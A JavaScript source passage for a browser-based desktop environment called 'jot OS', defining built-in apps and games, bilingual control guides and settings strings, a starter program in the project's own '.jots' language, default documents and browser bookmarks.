// Phase 4.15C: Original jot OS Desktop Environment
// Signature Command-Rail + Bottom Status-Strip OS design (non-macOS), zero .jots surface jargon,
// right-click context menus, live GainNode volume mixer, graphical Resource Monitor, 30+ command
// interactive Terminal (history/Tab/pipes), Browser<->Local PC drag-drop/import/export/clipboard,
// AI Auto-Discovery Hub, and live Hardware & Interface Recognition.
'use strict';

(() => {
  const $ = id => typeof document !== 'undefined' ? document.getElementById(id) : null;
  const enc = new TextEncoder(), dec = new TextDecoder();
  const sys = () => window.jotOsSys;
  const icApp = (id, sz = 24) => (window.jotIcons ? window.jotIcons.app(id, sz) : '◇');
  const icUi = (name, sz = 14) => (window.jotIcons ? window.jotIcons.ui(name, sz) : '');
  const icFile = (name, sz = 15) => (window.jotIcons ? window.jotIcons.file(name, sz) : '▤');

  const DCMD = {
    NOOP: 0, BOOT: 1, SLOT_SET: 2, TICK: 3, IPC_GRANT: 4, IPC_SEND: 5,
    IPC_REVOKE: 6, IPC_FORGE: 7, VAULT_SEAL: 8, VAULT_VERIFY: 9, ESC_CLEAR: 10,
  };
  const DW = {
    digest: 0, booted: 1, ticks: 2, switches: 3, activeSlots: 4, focused: 5,
    totalExecUs: 6, frameBudget: 7, ipcDelivered: 10, ipcRevoked: 11, ipcRefused: 12, pmmInUse: 13,
    logLines: 20, escActive: 30, escSlot: 31, escCount: 32, sys2Swaps: 33,
    vaultHash64: 40, vaultSeals: 41, vaultOk: 42, vaultBad: 43,
    slotBase: 64, slotStride: 16, ipcBase: 160, ipcStride: 8, telemetry: 256,
  };
  const REGIME_NAMES = ['Balanced', 'IPC Burst', 'Reject Storm', 'Sparse', 'Dense Burst', 'Sched Load'];
  const THEMES = ['obsidian', 'monolith', 'ember', 'slate', 'deepsea'];
  const VAULT_LS_KEY = 'jot_os_vault_v1';
  const VAULT_IDB_NAME = 'jot_os_vault_db';
  const VAULT_IDB_STORE = 'snapshots';

  const WASM_BUILTIN = [
    { id: 'starfighter', label: 'Starfighter HD', icon: '▲', path: 'apps/app_os_starfighter.jots', w: 780, h: 504, bgAudio: false, desc: 'Hardware WebGL2 3D lit space shooter + HDR Bloom & Studio SFX (Keys / Mouse / Gamepad)' },
    { id: 'music',       label: 'Music Player',   icon: '♫', path: 'apps/app_os_music.jots',       w: 380, h: 448, bgAudio: true,  desc: '3-track synthesizer music player with HDR GPU visualizer & studio reverb' },
    { id: 'breakout',    label: 'Breakout',       icon: '▣', path: 'apps/app_os_breakout.jots',    w: 420, h: 486, bgAudio: false, desc: 'HiDPI 2.5D PBR/SDF neon arcade with shatter physics & harmonic chime SFX' },
    { id: 'synth',       label: 'Wave Synth',     icon: '∿', path: 'apps/app_os_synth.jots',       w: 380, h: 448, bgAudio: false, desc: 'Live keyboard instrument with studio reverb mastering (Keys 1-8 / Mouse)' },
    { id: 'calc',        label: 'Calculator',     icon: '⊞', path: 'apps/app_os_calc.jots',        w: 356, h: 428, bgAudio: false, desc: 'Fast formally verified calculator (Keys 0-9 / Mouse)' },
  ];

  // Clear bilingual controls guides for built-in games & interactive Wasm apps (always shown in-window + Apps store)
  const APP_CONTROL_GUIDES = {
    starfighter: {
      barEn: [['WASD / ↑↓←→ / Drag', 'Move'], ['Space / Click', 'Fire'], ['Z', 'Boost'], ['Space / Enter', 'Restart']],
      barJa: [['WASD / ↑↓←→ / ドラッグ', '移動'], ['Space / クリック', '射撃'], ['Z', 'ブースト'], ['Space / Enter', '再開']],
      rowsEn: [
        ['Move Ship', 'WASD or Arrow Keys', 'Drag on screen', 'Left Stick / D-Pad'],
        ['Fire Laser', 'Space', 'Left Click', 'A / R1 / R2'],
        ['Hyper Boost', 'Z', '—', 'B / L1 / L2'],
        ['Restart (Game Over)', 'Space or Enter', '—', 'Start / A'],
      ],
      rowsJa: [
        ['自機移動', 'WASD / 矢印キー', '画面ドラッグ', '左スティック / 十字キー'],
        ['レーザー発射', 'Space', '左クリック', 'A / R1 / R2'],
        ['ハイパーブースト', 'Z', '—', 'B / L1 / L2'],
        ['リスタート (終了時)', 'Space / Enter', '—', 'Start / A'],
      ],
    },
    breakout: {
      barEn: [['←→ / A D / Drag', 'Paddle'], ['Space', 'Restart']],
      barJa: [['←→ / A D / ドラッグ', 'パドル移動'], ['Space', 'リスタート']],
      rowsEn: [
        ['Move Paddle', '← / → or A / D', 'Drag horizontally', 'Left Stick / D-Pad'],
        ['Restart (Clear / Over)', 'Space', '—', 'A / Start'],
      ],
      rowsJa: [
        ['パドル移動', '← / → または A / D', '左右ドラッグ', '左スティック / 十字キー'],
        ['リスタート (終了時)', 'Space', '—', 'A / Start'],
      ],
    },
    music: {
      barEn: [['Space / Click', 'Play / Pause'], ['1 · 2 · 3', 'Switch Track']],
      barJa: [['Space / クリック', '再生 / 一時停止'], ['1 · 2 · 3', '曲切替']],
      rowsEn: [
        ['Play / Pause', 'Space', 'Click Play button', 'A'],
        ['Select Track 1–3', 'Keys 1, 2, 3', 'Click Track buttons', '—'],
      ],
      rowsJa: [
        ['再生 / 一時停止', 'Space', '再生ボタンクリック', 'A'],
        ['曲切替 (1〜3)', '1 / 2 / 3 キー', 'トラックボタン', '—'],
      ],
    },
    synth: {
      barEn: [['1–8 / Click Keys', 'Play C4–C5'], ['Click Wave', 'Sine / Tri / Saw / Sqr']],
      barJa: [['1〜8 / 鍵盤クリック', '演奏 (C4〜C5)'], ['波形ボタン', '波形切替']],
      rowsEn: [
        ['Play Notes (C4–C5)', 'Keys 1–8', 'Click / hold piano keys', '—'],
        ['Waveform', '—', 'Click Sine / Tri / Saw / Sqr', '—'],
      ],
      rowsJa: [
        ['音階演奏 (C4〜C5)', '1〜8 キー', '鍵盤クリック / 長押し', '—'],
        ['波形切替', '—', 'Sine / Tri / Saw / Sqr ボタン', '—'],
      ],
    },
    calc: {
      barEn: [['0–9 / Click', 'Digits'], ['Enter', '='], ['Backspace', 'Clear']],
      barJa: [['0〜9 / クリック', '数字入力'], ['Enter', '計算 (=)'], ['Backspace', 'クリア (C)']],
      rowsEn: [
        ['Digits & Operators', 'Keys 0–9', 'Click keypad (+ − × ÷)', '—'],
        ['Evaluate (=)', 'Enter', 'Click =', 'Start'],
        ['Clear (C)', 'Backspace', 'Click C', '—'],
      ],
      rowsJa: [
        ['数字・四則演算', '0〜9 キー', 'キーパッドクリック (+ − × ÷)', '—'],
        ['計算実行 (=)', 'Enter', '= ボタン', 'Start'],
        ['クリア (C)', 'Backspace', 'C ボタン', '—'],
      ],
    },
  };

  function getAppControlBarItems(appId, source, fallbackDesc = '') {
    const isJa = osSettings.lang === 'ja';
    const g = APP_CONTROL_GUIDES[appId];
    if (g) return isJa ? g.barJa : g.barEn;
    const keys = inferAppControls(source, fallbackDesc);
    return [[keys, isJa ? '操作' : 'Controls']];
  }

  function escapeHtml(s) {
    return String(s == null ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
  }

  function renderControlBarHtml(appId, source, fallbackDesc = '') {
    const items = getAppControlBarItems(appId, source, fallbackDesc);
    return items.map(([k, act]) =>
      '<span class="wasm-ctrl-item"><kbd>' + escapeHtml(k) + '</kbd><span>' + escapeHtml(act) + '</span></span>'
    ).join('');
  }

  function renderControlTableHtml(appId, source, fallbackDesc = '') {
    const isJa = osSettings.lang === 'ja';
    const g = APP_CONTROL_GUIDES[appId];
    if (g) {
      const rows = isJa ? g.rowsJa : g.rowsEn;
      const hdr = isJa
        ? '<tr><th>操作</th><th>キーボード</th><th>マウス</th><th>パッド</th></tr>'
        : '<tr><th>Action</th><th>Keyboard</th><th>Mouse</th><th>Gamepad</th></tr>';
      return '<table class="wasm-ctrl-tbl"><thead>' + hdr + '</thead><tbody>' +
        rows.map(r => '<tr><td><b>' + escapeHtml(r[0]) + '</b></td><td><code>' + escapeHtml(r[1]) + '</code></td><td>' + escapeHtml(r[2]) + '</td><td>' + escapeHtml(r[3]) + '</td></tr>').join('') +
        '</tbody></table>';
    }
    const keys = inferAppControls(source, fallbackDesc);
    return '<div><b>' + (isJa ? '入力:' : 'Input:') + '</b> ' + escapeHtml(keys) + '</div>' +
      '<div><b>' + (isJa ? 'ゲームパッド:' : 'Gamepad:') + '</b> ' + (isJa ? '十字キー / 左スティック + A/B/X/Y/Start 自動割当' : 'D-Pad / Left Stick + A/B/X/Y/Start auto-mapped') + '</div>';
  }

  function refreshWasmControlBars() {
    for (let i = 0; i < 4; i++) {
      const s = slots[i];
      if (!s || s.state === 0) continue;
      const bar = $('desk-ctrl-bar-' + i);
      if (bar) {
        const meta = WASM_BUILTIN.find(a => a.id === s.appId);
        bar.innerHTML = renderControlBarHtml(s.appId, s.source, meta ? meta.desc : '');
      }
    }
  }

  // Everyday human-facing OS apps (Linux-style minimal core; games & extras are installed via Packages / AI)
  const NATIVE_APPS = [
    { id: 'browser',  label: 'Browser',          icon: '🌐', w: 940, h: 620, desc: 'Fast Wasm-shielded web browser (YouTube Hub, GitHub viewer, BM25 search, zero-script reader)' },
    { id: 'files',    label: 'Files',            icon: '◫', w: 820, h: 490, desc: '3-pane Vault & system Explorer (/home, /apps, /lib) with preview & local PC sync' },
    { id: 'notes',    label: 'Editor',           icon: '▤', w: 760, h: 500, desc: 'Multi-tab code & Markdown editor with line numbers, live preview & .jots Verify/Run' },
    { id: 'terminal', label: 'Terminal',         icon: '>_', w: 680, h: 430, desc: 'Rich OS shell (copy/paste, Tab path completion, pipes, .jots verify/run, AI)' },
    { id: 'ai',       label: 'AI Assistant',     icon: '✦', w: 720, h: 590, desc: 'Natural AI chat with code actions, context attach, verified app builder & AI hub' },
    { id: 'packages', label: 'Apps & Games',     icon: '⊞', w: 720, h: 590, desc: 'Launch, install, inspect & upgrade verified 60 FPS games and apps' },
    { id: 'monitor',  label: 'Resource Monitor', icon: '◈', w: 740, h: 530, desc: 'Live CPU/frame charts, memory blocks, security & tuning' },
    { id: 'devices',  label: 'Devices & I/O',    icon: '⏣', w: 610, h: 460, desc: 'Live CPU, GPU, audio, input, gamepad & local PC link' },
    { id: 'settings', label: 'Settings',         icon: '⚙', w: 800, h: 560, desc: 'Language (EN/日本語), timezone, clock, themes, wallpaper, GPU, audio & Vault' },
  ];

  const JOTS_STARTER_TEMPLATE = [
    '@import "lib/gfx2d.jots"',
    '@import "lib/ui.jots"',
    '@module hello_wave_mod',
    '@unit hello_wave',
    '@cap.grant(none)',
    '',
    '@fn hw_step(Fb:region_mut<u32,65536>, State:region_mut<u64,8192>, Audio:region_mut<i32,1024>, Tick:u64, Ptr:u64, Keys:u64, ParamA:u64, ParamB:u64) -> u64 {',
    '  proof.stack_bound(1024)',
    '  %bg:u32 = call.direct(gfx_rgb, 10, 14, 24)',
    '  call.direct(gfx_clear, Fb, 65536, %bg)',
    '  %px:u64 = call.direct(ui_ptr_x, Ptr)',
    '  %py:u64 = call.direct(ui_ptr_y, Ptr)',
    '  %pd:u64 = call.direct(ui_ptr_down, Ptr)',
    '  %t:u64 = iadd(Tick, ParamA)',
    '  %z:u64 = const.u64(0)',
    '  wave.while iter(%i = %z) -> (%iE) {',
    '    proof.terminates(max_steps = 16)',
    '    %go:bool = cmp.lt(%i, 16)',
    '    wave.cond(%go)',
    '    %x:u64 = imul(%i, 16)',
    '    %p0:u64 = imul(%i, 11)',
    '    %p1:u64 = iadd(%p0, %t)',
    '    %ang:u64 = bit.and(%p1, 127)',
    '    %tri:u64 = isub(127, %ang)',
    '    %hi:bool = cmp.gt(%ang, 63)',
    '    %w0:u64 = select.scalar(%hi, %tri, %ang)',
    '    %w2:u64 = imul(%w0, 2)',
    '    %h:u64 = iadd(28, %w2)',
    '    %y:u64 = isub(220, %h)',
    '    %r1:u64 = imul(%i, 11)',
    '    %r0:u64 = iadd(60, %r1)',
    '    %g1:u64 = imul(%i, 8)',
    '    %g0:u64 = isub(220, %g1)',
    '    %b0:u64 = iadd(140, %w0)',
    '    %col:u32 = call.direct(gfx_rgb, %r0, %g0, %b0)',
    '    call.direct(gfx_rect, Fb, 65536, 256, 256, %x, %y, 13, %h, %col)',
    '    %i1:u64 = iadd(%i, 1)',
    '    wave.yield(%i1)',
    '  }',
    '  %c_cur:u32 = call.direct(gfx_rgb, 240, 168, 72)',
    '  %c_hit:u32 = call.direct(gfx_rgb, 72, 212, 186)',
    '  %is_dn:bool = cmp.ne(%pd, 0)',
    '  %dot_c:u32 = select.scalar(%is_dn, %c_hit, %c_cur)',
    '  %sz:u64 = select.scalar(%is_dn, 18, 10)',
    '  call.direct(gfx_rect, Fb, 65536, 256, 256, %px, %py, %sz, %sz, %dot_c)',
    '  store.scalar(State, 0, Tick)',
    '  wave.return(Tick)',
    '}',
    '',
    '@axiom spec(Fb:region_mut<u32,65536>, State:region_mut<u64,8192>, Audio:region_mut<i32,1024>, Tick:u64, Ptr:u64, Keys:u64, ParamA:u64, ParamB:u64) -> u64 {',
    '  fp.mode(strict_ieee, ftz_daz=off)',
    '  axiom.grounding(dim: Fb -> State -> Audio, map: hello_wave(Tick, Ptr), oracle: spec(Fb, State, Audio, 0, 0, 0, 0, 0) == 0)',
    '  req region.disjoint_all(Fb, State, Audio)',
    '  req proof.align(Fb, 64)',
    '  req proof.align(State, 64)',
    '  req proof.align(Audio, 64)',
    '  req proof.borrow(Fb, exclusive)',
    '  req proof.borrow(State, exclusive)',
    '  req proof.borrow(Audio, exclusive)',
    '  req proof.zero_alloc()',
    '  ensures writes(Fb, State, Audio)',
    '}',
    '@topology topo(Fb, State, Audio, Tick, Ptr, Keys, ParamA, ParamB) {',
    '  tier.residency(Fb, l2_stream)',
    '  tier.residency(State, l1_hot)',
    '  tier.residency(Audio, l1_hot)',
    '  layout.synthesize(Fb, contiguous<align=64>)',
    '  layout.synthesize(State, contiguous<align=64>)',
    '  layout.synthesize(Audio, contiguous<align=64>)',
    '  core.pin(pcore, efficiency_class > 0)',
    '}',
    '@wave pipe<W=1>(Fb, State, Audio, Tick, Ptr, Keys, ParamA, ParamB) verifies_algebraic(spec) {',
    '  %z:u64 = const.u64(0)',
    '  wave.for %i = 0 to 1 step 1 unroll(1) {',
    '    proof.terminates(steps = 1)',
    '    proof.affine_bounds(%i < 1)',
    '    %t0:u64 = iadd(%z, %i)',
    '  }',
    '  %run:bool = cmp.ne(Tick, 0)',
    '  wave.if (%run) -> (%r:u64) {',
    '    %r1:u64 = call.direct(hw_step, Fb, State, Audio, Tick, Ptr, Keys, ParamA, ParamB)',
    '    wave.yield(%r1)',
    '  }',
    '  wave.else {',
    '    wave.yield(%z)',
    '  }',
    '  wave.return(%r)',
    '}',
    '@silicon[x86_64.avx2_golden_cove] lowers(pipe<W=1>) verifies_hybrid(spec) {',
    '  abi.reg_graph in(Fb=>rcx, State=>rdx, Audio=>r8, ctx=>r9) out(result=>rax) clobber(rax, rcx, rdx, r8, r9, r10, r11, ymm0..ymm5) save(rbx, rsi, rdi, r12, r13, r14, r15, ymm6..ymm15) preserve(win64_nonvolatile)',
    '  abi.spill_frame(auto, max_scratch=2048)',
    '  abi.call_graph(max_depth=8, max_stack_bytes=8192, acyclic=true)',
    '  code.dsb_align(64)',
    '  uop.lower(wave_ssa)',
    '  proof.hazard_free(no_syscall, no_rowhammer, no_evex, no_indirect_branch, vzeroupper_before_ret, wx_cfi)',
    '}',
  ].join('\n');

  function defaultVfs() {
    return {
      '/home/Documents/Welcome.txt': [
        'Welcome to jot OS',
        '=================',
        'A zero-LLVM, zero-trust formally verified WebAssembly desktop OS running natively in your browser.',
        '',
        'Quick Tips:',
        '  • Browser (🌐): YouTube Hub search & playback, GitHub repo viewer, BM25 search & Wasm Shield',
        '  • Editor (▤): Multi-tab code/Markdown editor with live preview & direct .jots Verify + Run',
        '  • Files (◫): 3-pane explorer (/home workspace + read-only /apps and /lib system sources)',
        '  • Terminal (>_): Type anywhere, Tab completion, pipes, verify / run / edit / neofetch commands',
        '  • AI Assistant (✦): Chat, code actions, Editor/Terminal context attach & verified app synthesis',
        '  • Games (▲ ▣): 60 FPS formally proven Wasm games (Keyboard / Mouse / Gamepad ready)',
        '  • Settings (⚙): Switch display language (English / 日本語), theme, wallpaper, GPU & SHA-256 Vault',
      ].join('\n'),
      '/home/Documents/Memo.md': [
        '# Workspace Notes',
        '- [x] Play background chiptune synth in Music Player (♫) and adjust volume in the taskbar',
        '- [ ] Try the Wasm Web Shield Lab or YouTube Hub inside Browser (🌐)',
        '- [ ] Open `/home/Apps/HelloWave.jots` in Editor (▤) and click **Verify & Run**',
        '- [ ] Run `verify /home/Apps/HelloWave.jots` or `neofetch` in Terminal (>_)',
      ].join('\n'),
      '/home/Documents/demo.html': [
        '<!doctype html><html><head><title>Local jot OS Page</title></head><body>',
        '<h1>jot OS Local Web Preview</h1>',
        '<p>This HTML file lives inside your SHA-256 verified <b>/home</b> VFS.</p>',
        '<script>window.__xss = "blocked by jot_browser_shield.wasm";</script>',
        '<ul><li>Zero-alloc O(N) Wasm sanitization</li><li>Runs 100% offline &amp; on GitHub Pages</li></ul>',
        '</body></html>',
      ].join('\n'),
      '/home/Apps/HelloWave.jots': JOTS_STARTER_TEMPLATE,
    };
  }

  // ---- Core Runtime State --------------------------------------------------------------------------------------
  const bootTimeMs = Date.now();
  let dk = null;
  let askFn = null;
  let initialized = false;
  let deskActive = false;
  let currentTheme = 'obsidian';
  const DEFAULT_OS_SETTINGS = () => ({
    lang: 'en',
    theme: 'obsidian',
    wallpaper: 'grid',
    uiScale: 100,
    reduceMotion: false,
    timezone: 'auto',
    hour12: false,
    showSeconds: false,
    showDate: true,
    gpuDefault: true,
    autoSaveVault: true,
    browserStrictShield: false,
  });
  let osSettings = DEFAULT_OS_SETTINGS();
  let settingsActiveTab = 'datetime';

  const TZ_OPTIONS = [
    { v: 'auto', labelEn: 'System Local (Auto)', labelJa: 'システム自動検出 (ローカル)' },
    { v: 'Asia/Tokyo', labelEn: 'Asia/Tokyo (JST, UTC+9)', labelJa: '東京 / Asia/Tokyo (JST, UTC+9)' },
    { v: 'UTC', labelEn: 'UTC (Coordinated Universal Time)', labelJa: 'UTC (協定世界時)' },
    { v: 'America/New_York', labelEn: 'America/New_York (EST/EDT)', labelJa: 'ニューヨーク / New York (EST/EDT)' },
    { v: 'America/Los_Angeles', labelEn: 'America/Los_Angeles (PST/PDT)', labelJa: 'ロサンゼルス / Los Angeles (PST/PDT)' },
    { v: 'Europe/London', labelEn: 'Europe/London (GMT/BST)', labelJa: 'ロンドン / London (GMT/BST)' },
    { v: 'Europe/Berlin', labelEn: 'Europe/Berlin (CET/CEST)', labelJa: 'ベルリン / Berlin (CET/CEST)' },
    { v: 'Asia/Singapore', labelEn: 'Asia/Singapore (SGT, UTC+8)', labelJa: 'シンガポール / Singapore (UTC+8)' },
    { v: 'Australia/Sydney', labelEn: 'Australia/Sydney (AEST/AEDT)', labelJa: 'シドニー / Sydney (AEST/AEDT)' },
  ];

  const I18N = {
    en: {
      settingsTitle: 'System Settings',
      navDatetime: 'Language & Time',
      navAppearance: 'Appearance',
      navGraphics: 'Graphics & Audio',
      navSecurity: 'Security & Vault',
      navAbout: 'About jot OS',
      menuSettings: 'Settings',
      menuMonitor: 'Resource Monitor & Shield',
      menuDevices: 'Devices & Interfaces',
      menuGrid: 'Arrange Windows (Grid)',
      menuSave: 'Seal & Save Workspace',
      menuBrain: 'Switch to Creative Brain Lab',
      menuOpt: 'Switch to Self-Optimizer Lab',
      menuShutdown: 'Shut down local server',
      barSearch: 'Search',
      spotPlaceholder: 'Jump to app or tool (Browser, Files, Editor, Terminal, AI, Settings…)',
      secLangTime: 'Language, Region & Clock',
      secLangTimeSub: 'Configure display language, IANA timezone, and status-bar clock format.',
      lblLang: 'Display Language',
      lblLangHint: 'Applies immediately to OS menus, rail, clock, and Settings.',
      lblTz: 'Timezone',
      lblTzHint: 'Controls taskbar clock, Settings preview, and Terminal date output.',
      lblHour12: '12-Hour Clock (AM / PM)',
      lblHour12Hint: 'Use 12-hour clock format instead of 24-hour military time.',
      lblSeconds: 'Show Seconds',
      lblSecondsHint: 'Display live ticking seconds in the bottom-right clock.',
      lblShowDate: 'Show Date in Taskbar',
      lblShowDateHint: 'Include short month & day alongside the time.',
      secAppear: 'Appearance & Desktop',
      secAppearSub: 'Customize color theme, wallpaper pattern, UI density, and motion.',
      lblTheme: 'Color Theme',
      lblWall: 'Wallpaper Pattern',
      lblScale: 'Interface Scale',
      lblScaleHint: 'Adjust overall desktop typography and spacing.',
      lblMotion: 'Reduce Motion',
      lblMotionHint: 'Disable window entrance animations and micro-transitions.',
      secGfx: 'Graphics & Audio Mastering',
      secGfxSub: 'Control default WebGL2 HDR GPU rendering and Studio Audio output.',
      lblGpu: 'WebGL2 HDR GPU Renderer',
      lblGpuHint: 'Use 3D lit GPU shaders & ACES Filmic bloom for verified Wasm apps.',
      lblVol: 'Master Volume',
      lblOutput: 'Audio Output Device',
      lblOutputHint: 'Route 44.1 kHz Studio Audio Bus to speakers or headphones.',
      btnOpenDev: 'Open Devices & Interfaces',
      secSec: 'Zero-Trust Security & Vault',
      secSecSub: 'Manage SHA-256 workspace sealing and Wasm Browser Shield defaults.',
      lblAutoSave: 'Auto-Seal Settings to Vault',
      lblAutoSaveHint: 'Automatically save preferences to SHA-256 verified storage on change.',
      lblStrictShield: 'Strict Wasm Browser Shield',
      lblStrictShieldHint: 'Default external URLs to zero-script Wasm-sanitized reader mode.',
      btnSaveNow: 'Seal & Save Vault Now',
      btnTamper: 'Run Tamper Audit',
      btnReset: 'Reset Defaults',
      secAbout: 'About jot OS',
      secAboutSub: 'Zero-LLVM, formally verified WebAssembly desktop operating system.',
      ctxNewNote: 'New Note on Desktop',
      ctxNewJots: 'New .jots App on Desktop',
      ctxNewFolder: 'New Folder on Desktop',
      ctxImport: 'Import File to Desktop…',
      ctxTerm: 'Open Terminal',
      ctxAi: 'AI Assistant · Chat & Build',
      ctxSettings: 'System Settings',
      ctxMonitor: 'Resource Monitor',
      ctxDevices: 'Devices & Interfaces',
      ctxGrid: 'Arrange Windows (Grid)',
      ctxCascade: 'Cascade Windows',
      ctxTheme: 'Next Theme',
      ctxSave: 'Seal & Save Workspace',
      muted: 'Muted',
      unmute: 'Unmute',
      mute: 'Mute',
      saved: 'Settings saved',
      resetDone: 'Settings restored to defaults',
    },
    ja: {
      settingsTitle: 'システム設定',
      navDatetime: '言語と時刻',
      navAppearance: '外観とテーマ',
      navGraphics: 'グラフィックスと音声',
      navSecurity: 'セキュリティと Vault',
      navAbout: 'システム情報',
      menuSettings: 'システム設定',
      menuMonitor: 'リソースモニター＆保護',
      menuDevices: 'デバイスとインターフェース',
      menuGrid: 'ウィンドウを整列 (グリッド)',
      menuSave: 'ワークスペースを署名保存',
      menuBrain: 'Creative Brain Lab へ切替',
      menuOpt: 'Self-Optimizer Lab へ切替',
      menuShutdown: 'ローカルサーバーを停止',
      barSearch: '検索',
      spotPlaceholder: 'アプリ・設定を検索 (Browser, Files, Editor, Terminal, AI, 設定…)',
      secLangTime: '言語・地域・時計',
      secLangTimeSub: '表示言語、タイムゾーン、タスクバー時計の表示形式を設定します。',
      lblLang: '表示言語',
      lblLangHint: 'メニュー・左レール・時計・設定画面に即時反映されます。',
      lblTz: 'タイムゾーン',
      lblTzHint: 'タスクバー時計・プレビュー時計・Terminal の date 表示に適用されます。',
      lblHour12: '12時間制表示 (午前/午後)',
      lblHour12Hint: '24時間制の代わりに 12時間制で時刻を表示します。',
      lblSeconds: '秒を表示する',
      lblSecondsHint: '右下の時計にリアルタイムの秒数を表示します。',
      lblShowDate: 'タスクバーに日付を表示',
      lblShowDateHint: '時刻の横に月日をあわせて表示します。',
      secAppear: '外観とデスクトップ',
      secAppearSub: 'カラーテーマ・壁紙パターン・UIサイズ・アニメーションをカスタマイズします。',
      lblTheme: 'カラーテーマ',
      lblWall: '壁紙パターン',
      lblScale: 'UI スケール',
      lblScaleHint: 'デスクトップ全体の文字サイズと密度を調整します。',
      lblMotion: '視差効果・アニメーションを減らす',
      lblMotionHint: 'ウィンドウ開閉やホバーのトランジションを無効化します。',
      secGfx: 'グラフィックスとサウンド',
      secGfxSub: 'WebGL2 HDR GPU レンダリングとスタジオオーディオ出力を設定します。',
      lblGpu: 'WebGL2 HDR GPU レンダラーを既定にする',
      lblGpuHint: '検証済み Wasm アプリで 3D シェーダー・ブルーム描画を有効にします。',
      lblVol: 'マスター音量',
      lblOutput: '音声出力デバイス',
      lblOutputHint: '44.1 kHz スタジオオーディオの出力先（スピーカー／イヤホン）を選びます。',
      btnOpenDev: 'デバイスとインターフェースを開く',
      secSec: 'ゼロトラスト保護と Vault',
      secSecSub: 'SHA-256 署名保存と Wasm Browser Shield の既定動作を管理します。',
      lblAutoSave: '設定変更時に Vault へ自動保存',
      lblAutoSaveHint: '変更を SHA-256 検証付きストレージへ自動的に保存します。',
      lblStrictShield: '厳格 Wasm Shield モード',
      lblStrictShieldHint: '外部ページを既定でスクリプト無効の Wasm 検証リーダーで開きます。',
      btnSaveNow: '今すぐ署名保存 (SHA-256)',
      btnTamper: '改ざん検知テストを実行',
      btnReset: '設定を初期化',
      secAbout: 'jot OS について',
      secAboutSub: 'Zero-LLVM・形式検証済み WebAssembly デスクトップ OS',
      ctxNewNote: 'デスクトップに新規メモを作成',
      ctxNewJots: 'デスクトップに新規 .jots アプリを作成',
      ctxNewFolder: 'デスクトップに新規フォルダを作成',
      ctxImport: 'ローカル PC からファイルをインポート…',
      ctxTerm: 'ターミナルを開く',
      ctxAi: 'AI アシスタント · チャット＆生成',
      ctxSettings: 'システム設定',
      ctxMonitor: 'リソースモニター',
      ctxDevices: 'デバイスとインターフェース',
      ctxGrid: 'ウィンドウを整列 (グリッド)',
      ctxCascade: 'ウィンドウを重ねて表示',
      ctxTheme: '次のテーマへ切替',
      ctxSave: 'ワークスペースを署名保存',
      muted: 'ミュート',
      unmute: 'ミュート解除',
      mute: 'ミュート',
      saved: '設定を保存しました',
      resetDone: '設定を初期状態に戻しました',
    },
  };

  function tr(key) {
    const lang = osSettings.lang === 'ja' ? 'ja' : 'en';
    return (I18N[lang] && I18N[lang][key]) || I18N.en[key] || key;
  }

  function resolvedTimeZone() {
    if (osSettings.timezone && osSettings.timezone !== 'auto') return osSettings.timezone;
    try { return Intl.DateTimeFormat().resolvedOptions().timeZone || 'UTC'; } catch { return 'UTC'; }
  }
  let focusedSlot = 0;
  let keysMask = 0n;
  let rafId = 0;
  let lastFrameMs = 0;
  let deskFps = 60, deskFrames = 0, deskFpsSince = 0;
  let deskDropped = 0;
  let sys1Timer = null;
  let clockTimer = null;
  let lastLogCount = 0;
  let lastVaultInfo = { verified: false, sha256: '', savedAt: 0, apps: 0, elites: 0 };
  let appLibrary = new Map();
  let builtinSourceCache = new Map();
  let vfs = defaultVfs();
  let vfsCwd = '/home/Documents';
  let activeNotePath = '/home/Documents/Welcome.txt';
  let termCwd = '/home';
  let termHistory = [];
  let termHistIdx = 0;
  let lastAiScan = { relayOk: false, latencyMs: 0, discovered: [] };
  let activeAiChoice = { provider: 'ollama', model: '', submodel: '', effort: '' };
  let aiCallInFlight = false;
  let activeAiAbort = null;
  let activeAiUserMsgId = 0;
  let aiActiveTab = 'chat'; // 'chat' | 'packages' | 'engines'
  let chatHistory = []; // { id, role: 'user'|'assistant'|'build', text, ts, typing?, label?, action? }
  let chatMsgSeq = 0;
  let installedPkgIds = new Set(['music', 'starfighter', 'breakout']); // Showcase HD 3D Starfighter, Breakout & Music; users install more via Packages / AI
  let filesFilter = '';
  let filesSelectedPath = '';
  const filesSelectedSet = new Set();
  let filesLastClickIdx = -1;
  const deskSelectedPaths = new Set();
  let lastMarqueeEndAt = 0;
  let sysLibCache = null; // Map<path, { bytes, sha256, content }>
  let editorTabs = []; // { path, content, savedContent, readOnly }
  let editorSplitMd = false;
  let editorFindOpen = false;
  let editorConsoleText = '';
  let aiAttachEditor = false;
  let aiAttachTerminal = false;
  let ytCorsInvCache = null;
  let recentlyInstalledId = '';
  let lastHwProbe = null;
  let webShield = null;
  let browserTabs = [];
  let activeBrowserTabId = 0;
  let browserTabSeq = 0;
  let ytHistory = []; // { id, title, author, ts }
  let ytSaved = [];   // { id, title, author }
  let browserBookmarks = [
    { title: 'Home', url: 'jot://home' },
    { title: 'YouTube', url: 'https://www.youtube.com' },
    { title: 'Wikipedia', url: 'https://en.wikipedia.org/wiki/WebAssembly' },
    { title: 'GitHub', url: 'https://github.com/WebAssembly/spec' },
    { title: 'Hacker News', url: 'https://news.ycombinator.com' },
    { title: 'OpenStreetMap', url: 'https://www.openstreetmap.org/export/embed.html?bbox=139.68%2C35.65%2C139.79%2C35.72&layer=mapnik', mode: 'live' },
    { title: 'Local HTML', url: 'jot://vfs/home/Documents/demo.html' },
    { title: 'Shield Lab', url: 'jot://shield' },
  ];

  const AI_SUBMODELS = {
    'cli:claude': [
      { v: '', label: 'Default (Claude CLI)' },
      { v: 'claude-opus-5-6', label: 'Claude Opus 5.6' },
      { v: 'claude-sonnet-5-6', label: 'Claude Sonnet 5.6' },
      { v: 'claude-fable-5-2', label: 'Claude Fable 5.2' },
      { v: 'claude-opus-5-5', label: 'Claude Opus 5.5' },
      { v: 'claude-sonnet-5-5', label: 'Claude Sonnet 5.5' },
      { v: 'claude-haiku-5-5', label: 'Claude Haiku 5.5' },
    ],
    'cli:codex': [
      { v: '', label: 'Default (Codex CLI)' },
      { v: 'gpt-6.3-astra', label: 'GPT-6.3 Astra' },
      { v: 'gpt-6.2-astra', label: 'GPT-6.2 Astra' },
      { v: 'gpt-6.2-sol', label: 'GPT-6.2 Sol' },
      { v: 'gpt-6.1-terra', label: 'GPT-6.1 Terra' },
      { v: 'gpt-6.1-sol', label: 'GPT-6.1 Sol' },
